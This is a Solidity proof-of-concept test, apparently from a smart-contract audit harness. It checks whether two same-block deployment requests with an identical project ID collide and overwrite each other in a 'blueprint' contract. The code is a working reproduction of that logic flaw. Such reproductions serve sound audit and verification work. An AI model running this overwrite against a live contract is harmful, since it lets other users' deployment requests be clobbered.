// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        bytes32 pid = keccak256("dup-project");
        string memory prop = "base64Proposal";
        string memory url1 = "https://server1.example";
        string memory url2 = "https://server2.example";

        // First request in this block
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url1);

        // Second request in the SAME block, same projectId + same base64Proposal, different serverURL
        bool ok2;
        bytes32 req2;
        try blueprint.createProjectIDAndDeploymentRequest(pid, prop, url2) returns (bytes32 r) {
            ok2 = true;
            req2 = r;
        } catch {
            ok2 = false;
        }

        // Claim requires the second call to succeed and overwrite the first request entry.
        assertTrue(ok2, "second request reverted: hardcoded index overwrite not reproducible");

        // If both succeeded, the requestIDs must collide (index hardcoded to 0) and only one entry exists.
        assertEq(req1, req2, "requestIDs should collide per claim");

        // Confirm the first request was overwritten: latest deployment request ID equals req2
        bytes32 latest = blueprint.getLatestDeploymentRequestID(address(this));
        assertEq(latest, req2, "latest deployment request should be the second one");
    }
}
